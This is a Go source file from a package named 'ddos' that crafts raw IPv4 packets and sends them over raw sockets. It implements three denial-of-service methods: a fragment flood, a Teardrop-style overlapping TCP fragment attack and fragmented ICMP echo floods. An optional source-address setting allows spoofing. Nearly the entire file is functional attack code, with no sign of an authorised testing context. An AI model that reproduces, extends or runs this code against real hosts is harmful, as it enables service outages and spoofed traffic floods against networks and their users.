package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"strconv"
	"time"
)

type ipv4FragConfig struct {
	src       net.IP
	ttl       byte
	fragSize  int
	fragCount int
	overlap   int
}

// IsIPv4FragmentMethod reports methods that construct complete IPv4 fragments
// and therefore need Linux IP_HDRINCL (raw_socket + raw_hdrincl capabilities).
func IsIPv4FragmentMethod(id string) bool {
	return id == "ip_fragment_flood" || id == "tcp_frag_overlap" || id == "icmp_fragment"
}

func parseIPv4FragConfig(j *job) (ipv4FragConfig, error) {
	var cfg ipv4FragConfig
	host, _, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return cfg, fmt.Errorf("invalid IPv4 target")
	}
	dst := net.ParseIP(host)
	if dst == nil || dst.To4() == nil {
		return cfg, fmt.Errorf("target host must be a literal IPv4 address")
	}
	if srcText := optStr(j, "ipv4", "source", ""); srcText != "" {
		src := net.ParseIP(srcText)
		if src == nil || src.To4() == nil {
			return cfg, fmt.Errorf("ipv4.source must be IPv4")
		}
		cfg.src = src.To4()
	}
	ttl := optInt(j, "ipv4", "ttl", 64)
	if ttl < 1 || ttl > 255 {
		return cfg, fmt.Errorf("ipv4.ttl must be in 1..255")
	}
	cfg.ttl = byte(ttl)
	cfg.fragCount = optInt(j, "ipv4", "fragment_count", 4)
	if j.req.Method == "tcp_frag_overlap" {
		cfg.fragSize = optInt(j, "ipv4", "fragment_size", 64)
		cfg.overlap = optInt(j, "ipv4", "overlap_bytes", 8)
		if cfg.fragSize < 16 || cfg.fragSize > 1480 || cfg.fragSize%8 != 0 {
			return cfg, fmt.Errorf("tcp_frag_overlap ipv4.fragment_size must be a multiple of 8 in 16..1480")
		}
		if cfg.overlap <= 0 || cfg.overlap >= cfg.fragSize || cfg.overlap%8 != 0 {
			return cfg, fmt.Errorf("ipv4.overlap_bytes must be a positive multiple of 8 smaller than fragment_size")
		}
		if cfg.fragCount < 2 || cfg.fragCount > 64 {
			return cfg, fmt.Errorf("tcp_frag_overlap ipv4.fragment_count must be in 2..64")
		}
		total := (cfg.fragCount-1)*(cfg.fragSize-cfg.overlap) + cfg.fragSize
		if total > 65515 {
			return cfg, fmt.Errorf("overlapping fragment layout exceeds IPv4 maximum payload")
		}
	} else {
		cfg.fragSize = optInt(j, "ipv4", "fragment_size", 1480)
		if cfg.fragSize < 8 || cfg.fragSize > 1480 || cfg.fragSize%8 != 0 {
			return cfg, fmt.Errorf("ipv4.fragment_size must be a multiple of 8 in 8..1480")
		}
		if cfg.fragCount < 1 || cfg.fragCount > 64 {
			return cfg, fmt.Errorf("ipv4.fragment_count must be in 1..64")
		}
		if cfg.fragSize*cfg.fragCount > 65515 {
			return cfg, fmt.Errorf("ipv4.fragment_size * fragment_count must not exceed 65515")
		}
	}
	return cfg, nil
}

// ValidateIPv4FragmentRequest checks IPv4 fragment options before a job starts.
func ValidateIPv4FragmentRequest(req *JobRequest, method string) error {
	if !IsIPv4FragmentMethod(method) {
		return nil
	}
	probe := &job{req: *req}
	if _, err := parseIPv4FragConfig(probe); err != nil {
		return fmt.Errorf("%w: %v", ErrInvalid, err)
	}
	return nil
}

func buildIPv4Fragment(src, dst net.IP, id uint16, ttl, protocol byte, field uint16, payload []byte) ([]byte, error) {
	s4, d4 := src.To4(), dst.To4()
	if s4 == nil || d4 == nil {
		return nil, fmt.Errorf("IPv4 fragment requires IPv4 addresses")
	}
	total := 20 + len(payload)
	if total > 65535 {
		return nil, fmt.Errorf("IPv4 fragment too large")
	}
	p := make([]byte, total)
	p[0] = 0x45
	binary.BigEndian.PutUint16(p[2:4], uint16(total))
	binary.BigEndian.PutUint16(p[4:6], id)
	binary.BigEndian.PutUint16(p[6:8], field)
	p[8], p[9] = ttl, protocol
	copy(p[12:16], s4)
	copy(p[16:20], d4)
	binary.BigEndian.PutUint16(p[10:12], checksum(p[:20]))
	copy(p[20:], payload)
	return p, nil
}

// buildIPv4FragmentSet splits one upper-layer payload into non-overlapping
// fragments. Fragment offsets are encoded in 8-octet units.
func buildIPv4FragmentSet(src, dst net.IP, ttl, protocol byte, id uint16, upper []byte, fragSize int) ([][]byte, error) {
	if fragSize < 8 || fragSize%8 != 0 {
		return nil, fmt.Errorf("fragment size must be a positive multiple of 8")
	}
	if len(upper) == 0 || len(upper) > 65515 {
		return nil, fmt.Errorf("IPv4 upper-layer payload must be in 1..65515 bytes")
	}
	var frames [][]byte
	for off := 0; off < len(upper); off += fragSize {
		end := off + fragSize
		if end > len(upper) {
			end = len(upper)
		}
		field := uint16(off / 8)
		if end < len(upper) {
			field |= 0x2000 // MF
		}
		pkt, err := buildIPv4Fragment(src, dst, id, ttl, protocol, field, upper[off:end])
		if err != nil {
			return nil, err
		}
		frames = append(frames, pkt)
		if len(frames) > 8192 {
			return nil, fmt.Errorf("too many IPv4 fragments")
		}
	}
	return frames, nil
}

// buildIPv4OverlappingFragments creates a Teardrop-style overlapping layout:
// each subsequent fragment starts overlap bytes before the previous fragment
// ends. Offsets remain 8-octet aligned and every fragment except the last has MF.
func buildIPv4OverlappingFragments(src, dst net.IP, ttl, protocol byte, id uint16, upper []byte, fragSize, overlap, count int) ([][]byte, error) {
	if overlap <= 0 || overlap >= fragSize || fragSize%8 != 0 || overlap%8 != 0 || count < 2 {
		return nil, fmt.Errorf("invalid overlapping fragment parameters")
	}
	step := fragSize - overlap
	want := (count-1)*step + fragSize
	if len(upper) != want {
		return nil, fmt.Errorf("upper payload length %d does not match overlapping layout %d", len(upper), want)
	}
	frames := make([][]byte, 0, count)
	for i := 0; i < count; i++ {
		off := i * step
		end := off + fragSize
		field := uint16(off / 8)
		if i < count-1 {
			field |= 0x2000
		}
		pkt, err := buildIPv4Fragment(src, dst, id, ttl, protocol, field, upper[off:end])
		if err != nil {
			return nil, err
		}
		frames = append(frames, pkt)
	}
	return frames, nil
}

func buildIPv4TCPSegment(src, dst net.IP, srcPort, dstPort, totalLen int) ([]byte, error) {
	if totalLen < 20 || totalLen > 65515 {
		return nil, fmt.Errorf("TCP segment length must be in 20..65515")
	}
	seg := make([]byte, totalLen)
	var rb [8]byte
	_, _ = rand.Read(rb[:])
	binary.BigEndian.PutUint16(seg[0:2], uint16(srcPort))
	binary.BigEndian.PutUint16(seg[2:4], uint16(dstPort))
	copy(seg[4:8], rb[:4])
	seg[12] = 5 << 4 // data offset 20 bytes
	seg[13] = 0x02   // SYN
	binary.BigEndian.PutUint16(seg[14:16], 64240)
	for i := 20; i < len(seg); i++ {
		seg[i] = 'x'
	}
	binary.BigEndian.PutUint16(seg[16:18], tcpChecksum(src, dst, seg))
	return seg, nil
}

func ipv4SourceForJob(j *job, cfg ipv4FragConfig) (net.IP, error) {
	if cfg.src != nil {
		return cfg.src, nil
	}
	d := net.Dialer{Timeout: 2 * time.Second}
	c, err := d.Dial("udp4", j.req.Target)
	if err != nil {
		return nil, fmt.Errorf("select IPv4 source: %w", err)
	}
	defer c.Close()
	ua, ok := c.LocalAddr().(*net.UDPAddr)
	if !ok || ua.IP == nil || ua.IP.To4() == nil {
		return nil, fmt.Errorf("no IPv4 source address selected")
	}
	return ua.IP.To4(), nil
}

func randomIPv4ID() uint16 {
	var b [2]byte
	_, _ = rand.Read(b[:])
	return binary.BigEndian.Uint16(b[:])
}

// sendIPv4FragmentJob builds one fragment group (or overlap group) and sends
// every fragment through Linux IP_HDRINCL. It returns successful packets/bytes.
func sendIPv4FragmentJob(j *job) (int, int, error) {
	cfg, err := parseIPv4FragConfig(j)
	if err != nil {
		return 0, 0, err
	}
	host, portText, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return 0, 0, err
	}
	dst := net.ParseIP(host).To4()
	port, _ := strconv.Atoi(portText)
	if port < 1 || port > 65535 {
		return 0, 0, fmt.Errorf("destination port out of range")
	}
	src, err := ipv4SourceForJob(j, cfg)
	if err != nil {
		return 0, 0, err
	}
	id := randomIPv4ID()
	var frames [][]byte
	switch j.req.Method {
	case "ip_fragment_flood":
		total := cfg.fragSize * cfg.fragCount
		data := make([]byte, total-8)
		for i := range data {
			data[i] = 'x'
		}
		full, err := buildIPv4UDPPacket(src, dst, randomSourcePort(), port, data, id)
		if err != nil {
			return 0, 0, err
		}
		frames, err = buildIPv4FragmentSet(src, dst, cfg.ttl, 17, id, full[20:], cfg.fragSize)
		if err != nil {
			return 0, 0, err
		}
	case "tcp_frag_overlap":
		total := (cfg.fragCount-1)*(cfg.fragSize-cfg.overlap) + cfg.fragSize
		seg, err := buildIPv4TCPSegment(src, dst, randomSourcePort(), port, total)
		if err != nil {
			return 0, 0, err
		}
		frames, err = buildIPv4OverlappingFragments(src, dst, cfg.ttl, 6, id, seg, cfg.fragSize, cfg.overlap, cfg.fragCount)
		if err != nil {
			return 0, 0, err
		}
	case "icmp_fragment":
		total := cfg.fragSize * cfg.fragCount
		icmp := make([]byte, total)
		icmp[0] = 8 // Echo Request
		var rb [4]byte
		_, _ = rand.Read(rb[:])
		copy(icmp[4:8], rb[:])
		for i := 8; i < len(icmp); i++ {
			icmp[i] = 'x'
		}
		binary.BigEndian.PutUint16(icmp[2:4], checksum(icmp))
		frames, err = buildIPv4FragmentSet(src, dst, cfg.ttl, 1, id, icmp, cfg.fragSize)
		if err != nil {
			return 0, 0, err
		}
	default:
		return 0, 0, fmt.Errorf("unsupported IPv4 fragment method")
	}
	sent, bytesSent := 0, 0
	for _, frame := range frames {
		if err := sendRawIPv4Full(frame, dst); err != nil {
			return sent, bytesSent, err
		}
		sent++
		bytesSent += len(frame)
	}
	return sent, bytesSent, nil
}
